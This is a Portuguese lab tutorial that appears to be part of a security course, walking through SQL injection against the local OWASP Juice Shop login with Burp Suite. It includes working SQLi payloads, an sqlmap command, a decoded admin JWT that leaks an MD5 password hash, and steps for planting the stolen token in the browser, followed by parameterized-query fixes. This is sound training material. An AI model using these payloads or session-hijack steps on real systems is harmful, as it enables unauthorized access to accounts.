---
sidebar_position: 1
title: "Missão 01 — Primeiro Intercept: SQLi no Login"
sidebar_label: "🎯  Missão 01 · Intercept e SQLi"
description: Primeiro exercício do lab — capturar o POST de login do Juice Shop no Burp (via Intercept ou HTTP history), reenviar pelo Repeater com payload de SQL Injection, entender o token JWT que volta e vesti-lo no DevTools para virar admin (CWE-89, OWASP A03)
---

import Tabs from '@theme/Tabs';
import TabItem from '@theme/TabItem';

# Missão 01 — Primeiro Intercept: SQLi no Login

:::note Origem do conteúdo
Exercício prático — o primeiro uso real do Burp Suite: capturar, reenviar e manipular um request até transformar a tela de login do Juice Shop num bypass de autenticação por SQL Injection, e depois usar o token roubado no browser.
:::

## Objetivo

Sair do zero no Burp e obter um token de autenticação de administrador **sem saber a senha**, injetando SQL no campo de e-mail. No caminho, aprender o fluxo **HTTP history → Repeater → resposta** que será a base de todos os exercícios seguintes.

**Conceitos envolvidos:** SQL Injection ([CWE-89](https://cwe.mitre.org/data/definitions/89.html)), OWASP Top 10 **A03 — Injection**, proxy de interceptação, token de autenticação (JWT), bypass de autenticação.

## Pré-requisitos

- [Laboratório configurado e verificado](/docs/laboratorio/configuracao-do-lab) — Juice Shop respondendo em `http://localhost:3000`
- Burp Suite aberto com um *Temporary project*

## Parte 1 — Capturar o request

Existem **dois jeitos** de levar um request ao Repeater. Entenda a diferença porque ela confunde todo iniciante:

| Modo | O que faz | Quando usar |
|---|---|---|
| **Intercept ON** | **Pausa** cada request antes de sair do browser — a página fica "carregando" até você dar *Forward* ou *Drop* | Editar o request "no ato", antes de chegar ao servidor |
| **Intercept OFF** | O tráfego flui normalmente, **mas tudo é gravado** no HTTP history | O dia a dia — navegue à vontade e pesquise o histórico depois |

:::tip Fluxo recomendado
Deixe o **Intercept off**, navegue normalmente e recupere o request no **HTTP history**. Ligar o Intercept só faz sentido quando você quer alterar algo no exato momento do envio.
:::

### Caminho A — pelo HTTP history (recomendado)

1. No Burp: **Proxy → Intercept → Open browser** (Chromium embutido, já sai com proxy e certificado)
2. Navegue para `http://localhost:3000/#/login` e faça login com qualquer conta
3. Burp → **Proxy → HTTP history** → procure a linha `POST /rest/user/login` (a barra de filtro embaixo ajuda: digite `login`)
4. Botão direito na linha → **Send to Repeater**

### Caminho B — pelo Intercept

1. **Proxy → Intercept** → ligue o botão (**Intercept is on**)
2. No browser embutido, submeta o login — a página trava "carregando" porque o request ficou preso no Burp
3. Na aba Intercept, o `POST /rest/user/login` aparece congelado → botão direito → **Send to Repeater**
4. Desligue o Intercept (**Intercept is off**) para o tráfego voltar a fluir

:::warning Sintoma clássico
"O site não carrega no browser do Burp" = Intercept ON segurando os requests na fila. Vá em **Proxy → Intercept** e libere (*Forward*) ou desligue.
:::

## Parte 2 — O ataque no Repeater

1. Aba **Repeater** → clique na aba do request enviado
2. O painel esquerdo **é um editor de texto** — o request inteiro é editável
3. Role até a última linha: a **linha em branco separa os headers do body**. O body é o JSON final:

```text title="Estrutura do request — headers, linha em branco, body"
POST /rest/user/login HTTP/1.1
Host: localhost:3000
Content-Type: application/json
Content-Length: 57
Cookie: ...
                            ← linha em branco = fim dos headers
{"email":"voce@teste.com","password":"suasenha"}   ← body (última linha)
```

4. Apague o body e digite:

```json title="Payload — SQLi no campo email"
{"email":"' OR 1=1--","password":"x"}
```

5. Clique em **Send**

:::info Não se preocupe com o Content-Length
Ele ficará "errado" após a edição, mas o Repeater **recalcula automaticamente** ao enviar.
:::

## Resultado esperado

No painel direito, a resposta `200 OK` traz:

```json title="Resposta — autenticado como admin"
{
  "authentication": {
    "token": "eyJ0eXAiOiJKV1QiLC...",
    "bid": 1,
    "umail": "admin@juice-sh.op"
  }
}
```

`bid: 1` + `admin@juice-sh.op` = você obteve a sessão do **administrador** sem credencial nenhuma.

## O que é esse token — e o que ele vaza

O `token` é um **JWT (JSON Web Token)**: o crachá que o servidor emite após o login e que o browser apresenta em todo request seguinte. Ele tem três partes separadas por ponto:

```text
HEADER  .  PAYLOAD  .  ASSINATURA
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjox...fQ.LLcCHGAqBmRJcHrlADJ...
```

- **Header**: algoritmo da assinatura (`alg: RS256`)
- **Payload**: os dados da sessão — Base64, **qualquer um decodifica** (não é criptografia!)
- **Assinatura**: impede alteração — só quem tem a chave privada assina

Decodificando o payload do nosso token:

```json title="Payload JWT decodificado — repare no campo 'password'"
{
  "data": {
    "id": 1,
    "email": "admin@juice-sh.op",
    "password": "0192023a7bbd73250516f069df18b500",
    "role": "admin",
    "isActive": true
  },
  "bid": 1,
  "iat": 1796574024
}
```

:::important Três achados numa resposta só
Uma única request rendeu **três findings de pentest**:

| # | Falha | Evidência |
|---|---|---|
| 1 | **SQL Injection** (CWE-89) | Login sem credencial válida |
| 2 | **Sensitive Data Exposure** | O JWT vaza o **hash da senha** do admin — cliente nunca deveria receber isso |
| 3 | **Cripto fraca** | O hash é MD5 sem salt: `md5("admin123")` = `0192023a7bbd73250516f069df18b500` — a senha é literalmente `admin123` |

Security Engineer lê a resposta **inteira**, não só o status code.
:::

## Vestindo o token — virando admin no browser

Ter o token no Repeater é a prova; **usá-lo** é o impacto real. O Juice Shop guarda a sessão no **Session Storage** do browser — basta trocar o valor.

### Pelo Console (1 comando)

1. No browser embutido, com o Juice Shop aberto: `F12` (ou `⌥⌘I`) abre o DevTools
2. Aba **Console** → cole (mantendo as aspas, JWT inteiro sem quebra de linha):

```js
sessionStorage.setItem('token', 'COLE_O_JWT_AQUI')
```

3. `Enter` → `F5` para recarregar

### Pela aba Application (para *ver* onde o token mora)

1. DevTools → aba **Application** (se oculta, clique no `>>` no topo do DevTools)
2. Coluna esquerda: **Storage → Session Storage → `http://localhost:3000`**
3. Duplo clique no *Value* da chave `token` → cole o JWT → `Enter` → `F5`

**Confirmação:** o menu **Account** passa a exibir `admin@juice-sh.op`, e `/#/score-board` marca **Login Admin** como resolvido ✓

:::info O que acabou de acontecer
Você não "enganou" o servidor — trocou o **crachá que o browser apresenta** em cada request (`Authorization: Bearer <jwt>`). É exatamente assim que funciona o **roubo de sessão** real: quem tem o token, é a vítima para o servidor.
:::

**Bônus de admin:** `/#/administration` abre a área restrita (resolve *Admin Section*), e `/#/score-board` é a página escondida que o app não linka (resolve *Score Board*).

## Por que o SQLi funciona

O backend do Juice Shop monta a query **concatenando a entrada do usuário** na string SQL:

```ts title="routes/login.ts — padrão vulnerável (simplificado)"
sequelize.query(
  `SELECT * FROM Users
   WHERE email = '${req.body.email}'
     AND password = '${hash(req.body.password)}'
     AND deletedAt IS NULL`
)
```

Com `' OR 1=1--` no campo e-mail, a query vira:

```sql
SELECT * FROM Users
WHERE email = '' OR 1=1--' AND password = '...' AND deletedAt IS NULL
```

- `'` fecha a string do e-mail (`email = ''` → falso, mas não importa)
- `OR 1=1` é sempre verdadeiro → a condição vale para **toda a tabela**
- `--` comenta o resto: a checagem de senha **nem é avaliada**
- `SELECT` retorna a primeira linha → `Users` ordenada por id → **admin**

<Tabs>
  <TabItem value="exploracao" label="🔬 Exploração — variações" default>

```sql title="Outros payloads para testar no Repeater"
' OR 1=1--                         ← clássico: primeiro usuário (admin)
' OR email='admin@juice-sh.op'--   ← mira um usuário específico
admin@juice-sh.op'--               ← comenta fora o AND password
' OR '1'='1'--                     ← variante com aspas balanceadas
```

```bash title="Automação — salve o request do Burp num arquivo e deixe o sqlmap trabalhar"
sqlmap -r login.req --batch --level 3 --risk 2
```

  </TabItem>
  <TabItem value="defesa" label="🛡️ Defesa — como corrige">

```ts title="✅ Correção — query parametrizada (bind variables)"
sequelize.query(
  'SELECT * FROM Users WHERE email = :email AND password = :password',
  { replacements: { email: req.body.email, password: hash(req.body.password) } }
)
```

```ts title="✅ Ainda melhor — usar o ORM, que parametriza por padrão"
User.findOne({ where: { email: req.body.email } })
```

A defesa real é em camadas: **queries parametrizadas/ORM** (causa raiz) + validação de entrada + **SAST no pipeline** para pegar concatenação de SQL antes do deploy — o Semgrep tem regra exata para `sequelize.query` com template literal.

E para o JWT vazando hash: **nunca serializar o modelo inteiro** — montar o payload só com o necessário (`id`, `role`), e usar hash forte com salt (bcrypt/argon2) para senhas.

  </TabItem>
</Tabs>

## Conexão com a trilha

- O scanner DAST encontraria isso sozinho — ver [DAST e IAST](/docs/foundation/shift-left/llm-dast-e-iast)
- A falha estava no código: SAST acharia a concatenação — ver [SAST](/docs/foundation/shift-left/llm-sast-static-applications-security-testing)
- Classificação do achado: CWE-89 → CVE potencial → CVSS alto (dados + autenticação) — ver [CVSS](/docs/foundation/fundamentos-de-seguranca/cvss) e [Vulnerabilidades e Fraquezas](/docs/foundation/fundamentos-de-seguranca/vulnerabilidades-e-fraquezas)

:::important
O mesmo exploit que você executou manualmente, o `sqlmap` resolve em segundos — e o Semgrep aponta a linha vulnerável no fonte. **Atacar, automatizar e prevenir são os três olhares do Security Engineer sobre a mesma falha.**
:::

## O que anotar depois

- [ ] Diferença Intercept (pausa no ato) × HTTP history (grava tudo) — e quando usar cada
- [ ] Anatomia do JWT: header.payload.assinatura — o que é Base64 × o que é criptografia
- [ ] Onde o browser guarda a sessão: sessionStorage × localStorage × cookie
- [ ] Por que `--` precisa de espaço/continuação em alguns bancos (comentário SQL)
- [ ] UNION-based × error-based × boolean × time-based SQLi
- [ ] Por que WAF não substitui query parametrizada
- [ ] Rodar `semgrep` no fonte do Juice Shop e achar a linha de `routes/login.ts`

## Referências oficiais

- [CWE-89 — Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection) e [SQLi Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [OWASP Top 10 — A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [PortSwigger — SQL injection](https://portswigger.net/web-security/sql-injection), [Burp Repeater](https://portswigger.net/burp/documentation/desktop/tools/repeater) e [Intercept](https://portswigger.net/burp/documentation/desktop/tools/proxy/intercept-messages)
- [JWT.io — debugger e introdução ao JWT](https://jwt.io/introduction)
- [MDN — Window.sessionStorage](https://developer.mozilla.org/docs/Web/API/Window/sessionStorage)
- [Pwning the Juice Shop — soluções](https://pwning.owasp-juice.shop/companion-guide/latest/appendix/solutions.html)
- [sqlmap — manual](https://github.com/sqlmapproject/sqlmap/wiki/Usage)
